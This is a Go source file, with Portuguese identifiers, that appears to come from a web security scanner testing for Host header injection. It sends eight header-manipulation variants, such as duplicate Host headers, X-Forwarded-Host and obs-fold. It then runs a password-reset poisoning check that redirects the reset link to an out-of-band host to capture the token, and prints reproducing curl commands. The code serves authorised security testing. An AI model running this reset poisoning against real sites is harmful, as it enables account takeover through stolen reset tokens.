package main

import (
	"context"
	"fmt"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"time"
)

type varHost struct {
	nome     string
	precisaR bool
	nota     string
	monta    func(a *app, u string, alvoHost, injetado string) sonda
}

var variantesHost = []varHost{
	{"host", false, "o cabeçalho Host trocado inteiro",
		func(a *app, u, alvo, inj string) sonda {
			return sonda{Metodo: "GET", URL: u, Host: inj}
		}},
	{"xfh", false, "X-Forwarded-Host, que frameworks preferem ao Host quando confiam no proxy",
		func(a *app, u, alvo, inj string) sonda {
			return sonda{Metodo: "GET", URL: u, Hdrs: [][2]string{{"X-Forwarded-Host", inj}}}
		}},
	{"forwarded", false, "Forwarded: host= (RFC 7239)",
		func(a *app, u, alvo, inj string) sonda {
			return sonda{Metodo: "GET", URL: u, Hdrs: [][2]string{{"Forwarded", "host=" + inj}}}
		}},
	{"host-porta", false, "porta arbitrária colada no Host real",
		func(a *app, u, alvo, inj string) sonda {
			return sonda{Metodo: "GET", URL: u, Host: semPorta(alvo) + ":1337"}
		}},
	{"dup-host", true, "DOIS cabeçalhos Host: a borda lê o primeiro, a origem lê o segundo",
		func(a *app, u, alvo, inj string) sonda {
			return sonda{Metodo: "GET", URL: u, Raw: true, RawOpts: rawOpts{
				SemHost: true,
				Linhas:  [][2]string{{"Host", alvo}, {"Host", inj}},
			}}
		}},
	{"host-sem-valor", true, "X-Forwarded-Host vazio seguido do mesmo cabeçalho com valor",
		func(a *app, u, alvo, inj string) sonda {
			return sonda{Metodo: "GET", URL: u, Raw: true, RawOpts: rawOpts{
				Linhas: [][2]string{{"X-Forwarded-Host", ""}, {"X-Forwarded-Host", inj}},
			}}
		}},
	{"absolute-uri", true, "URI absoluta na request-line, com o Host correto ao lado",
		func(a *app, u, alvo, inj string) sonda {
			p := caminhoDe(u)
			return sonda{Metodo: "GET", URL: u, Raw: true, RawOpts: rawOpts{
				LinhaPedido: "GET http://" + inj + p + " HTTP/1.1",
			}}
		}},
	{"dobra", true, "dobra de linha (obs-fold): uma linha lógica para quem segue a RFC, duas para quem não segue",
		func(a *app, u, alvo, inj string) sonda {
			return sonda{Metodo: "GET", URL: u, Raw: true, RawOpts: rawOpts{
				Literais: []string{dobra("X-Forwarded-Host", alvo, inj)},
			}}
		}},
}

func caminhoDe(u string) string {
	p, err := url.Parse(u)
	if err != nil {
		return "/"
	}
	s := p.EscapedPath()
	if s == "" {
		s = "/"
	}
	if p.RawQuery != "" {
		s += "?" + p.RawQuery
	}
	return s
}

func (a *app) varrerHost(ctx context.Context) {
	u, err := url.Parse(a.o.url)
	if err != nil {
		a.fatal(err.Error())
	}
	alvoHost := u.Host
	oobHost := a.o.oobHost
	nonce := a.novoNonce()
	injetado := oobHost
	if injetado == "" {
		injetado = nonce + ".invalid"
		a.aviso("sem -oob: o modo host só reporta REFLEXÃO, marcada como não-achado")
	}
	injComNonce := injetado
	if oobHost != "" {
		injComNonce = oobHost + "/hcp-" + nonce
	}
	a.prog(fmt.Sprintf("Host header injection: %d variantes, host injetado %s", len(variantesHost), injComNonce))

	respostas, erros, ultimoErro := 0, 0, ""
	for _, v := range variantesHost {
		if ctx.Err() != nil || a.pararTudo {
			return
		}
		inj := injComNonce
		if v.nome == "host" || v.nome == "dup-host" || v.nome == "absolute-uri" {
			inj = injetado
		}
		alvoU := a.comBuster(a.o.url, "query", a.novoBuster())
		s := v.monta(a, alvoU, alvoHost, inj)
		s.IP = a.o.pin
		if v.precisaR && !a.o.raw {
			a.cob.VariantesPuladas++
			a.prog(v.nome + ": pulada (exige a camada crua; ligue com -raw)")
			continue
		}
		r, err := a.cli.fazer(ctx, s)
		if err != nil {
			erros++
			ultimoErro = err.Error()
			a.aviso(v.nome + ": " + err.Error())
			emit("hostinj", evt{"variante": v.nome, "host_injetado": inj, "onde": "nenhum",
				"oob_hit": false, "raw": s.Raw, "erro": err.Error()})
			continue
		}
		respostas++
		alvoProcura := inj
		if v.nome == "host-porta" {
			alvoProcura = semPorta(alvoHost) + ":1337"
		}
		onde := "nenhum"
		loc := r.Hdr.Get("Location")
		switch {
		case loc != "" && strings.Contains(loc, alvoProcura):
			onde = "location"
		case strings.Contains(string(r.Corpo), alvoProcura):
			onde = "body"
		}
		emit("hostinj", evt{"variante": v.nome, "host_injetado": alvoProcura, "status": r.Status,
			"onde": onde, "oob_hit": false, "raw": s.Raw})
		if onde != "nenhum" {
			a.finding("host-header-refletido", "info",
				"o host que eu mandei volta na resposta ("+v.nome+")",
				"variante "+v.nome+" ("+v.nota+"): "+alvoProcura+" apareceu em "+onde+" com status "+
					fmt.Sprint(r.Status)+". ISTO NÃO É ACHADO — é reflexão. O que promove é o link chegar "+
					"num e-mail ou num redirecionamento que outra pessoa siga; a prova disso é o hit no oobcatch.",
				a.o.url, []string{fmt.Sprintf("curl -s -D- -o /dev/null -H 'X-Forwarded-Host: %s' '%s'", alvoProcura, a.o.url)})
		} else if a.o.verbose {
			a.prog(fmt.Sprintf("%s: status %d, host injetado não aparece na resposta", v.nome, r.Status))
		}
	}
	if respostas == 0 && erros > 0 && ctx.Err() == nil {
		a.fatal(fmt.Sprintf("nenhuma das %d variantes obteve resposta do alvo (último erro: %s)", erros, ultimoErro))
	}
	if a.o.reset != "" {
		a.dispararReset(ctx, injComNonce, nonce)
	}
}

func (a *app) dispararReset(ctx context.Context, injetado, nonce string) {
	if a.o.conta == "" {
		a.fatal("-reset exige -conta <e-mail da SUA caixa de teste>: um reset é e-mail real disparado por serviço de terceiro")
	}
	base, err := url.Parse(a.o.url)
	if err != nil {
		a.fatal(err.Error())
	}
	alvo := base.Scheme + "://" + base.Host + a.o.reset
	corpo := "email=" + url.QueryEscape(a.o.conta)
	a.prog("disparando UM reset para " + a.o.conta + " em " + alvo + " com X-Forwarded-Host: " + injetado)
	r, err := a.cli.fazer(ctx, sonda{Metodo: "POST", URL: alvo, Corpo: []byte(corpo), IP: a.o.pin,
		Hdrs: [][2]string{{"X-Forwarded-Host", injetado}, {"X-Forwarded-Proto", "http"}}})
	if err != nil {
		a.aviso("reset falhou: " + err.Error())
		return
	}
	emit("hostinj", evt{"variante": "reset", "host_injetado": injetado, "status": r.Status,
		"onde": "email", "oob_hit": false, "raw": false})
	a.prog(fmt.Sprintf("reset respondeu %d — esperando até %s por um hit no oobcatch com hcp-%s",
		r.Status, a.o.wait, nonce))

	hit, caminho := a.esperarOob(ctx, "hcp-"+nonce, a.o.wait)
	if !hit {
		a.prog("nenhum hit no oobcatch dentro de " + fmtDur(a.o.wait) + ": o resultado é PENDENTE, não negativo — " +
			"o link só é buscado quando alguém o abre.")
		emit("finding", evt{"ftype": "host-header-pendente", "sev": "info",
			"title": "reset disparado, sem hit no oobcatch dentro da janela",
			"detail": "o e-mail pode ter sido enviado com o link envenenado e ainda não ter sido aberto. " +
				"Resultado PENDENTE: ausência de hit aqui é ausência de teste, não ausência de vulnerabilidade. " +
				"O passo de abrir a caixa é humano e não foi executado (a ferramenta não lê e-mail por IMAP).",
			"alvo": alvo})
		return
	}
	emit("hostinj", evt{"variante": "reset", "host_injetado": injetado, "onde": "email",
		"oob_hit": true, "oob_path": caminho, "raw": false})
	a.finding("host-header-takeover", "crit", "o token do reset chegou no MEU host",
		"o link do e-mail de recuperação foi construído com o host que eu injetei: o oobcatch registrou "+
			caminho+", que carrega o nonce desta execução e o token do reset da conta "+a.o.conta+
			". Quem clicar no e-mail entrega o token a quem controlar aquele host. O passo de abrir a caixa de "+
			"e-mail é humano e não foi executado por esta ferramenta.",
		alvo, []string{
			fmt.Sprintf("curl -s -o /dev/null -D- -X POST -H 'X-Forwarded-Host: %s' -d 'email=%s' '%s'", injetado, a.o.conta, alvo),
			"# e observar o oobcatch: oobcatch -p 8000 -l ./oob-logs",
		})
}

func (a *app) esperarOob(ctx context.Context, marca string, dur time.Duration) (bool, string) {
	fim := time.Now().Add(dur)
	for time.Now().Before(fim) {
		if ctx.Err() != nil {
			return false, ""
		}
		if p, ok := procurarOob(a.o.oobLog, marca); ok {
			return true, p
		}
		select {
		case <-ctx.Done():
			return false, ""
		case <-time.After(2 * time.Second):
		}
	}
	p, ok := procurarOob(a.o.oobLog, marca)
	return ok, p
}

func procurarOob(dir, marca string) (string, bool) {
	ents, err := os.ReadDir(dir)
	if err != nil {
		return "", false
	}
	for _, e := range ents {
		if e.IsDir() {
			continue
		}
		b, err := os.ReadFile(filepath.Join(dir, e.Name()))
		if err != nil {
			continue
		}
		if strings.Contains(string(b), marca) {
			return primeiraLinha(primeiraLinhaDe(string(b)), 160), true
		}
	}
	return "", false
}

func primeiraLinhaDe(s string) string {
	if i := strings.IndexByte(s, '\n'); i >= 0 {
		return s[:i]
	}
	return s
}
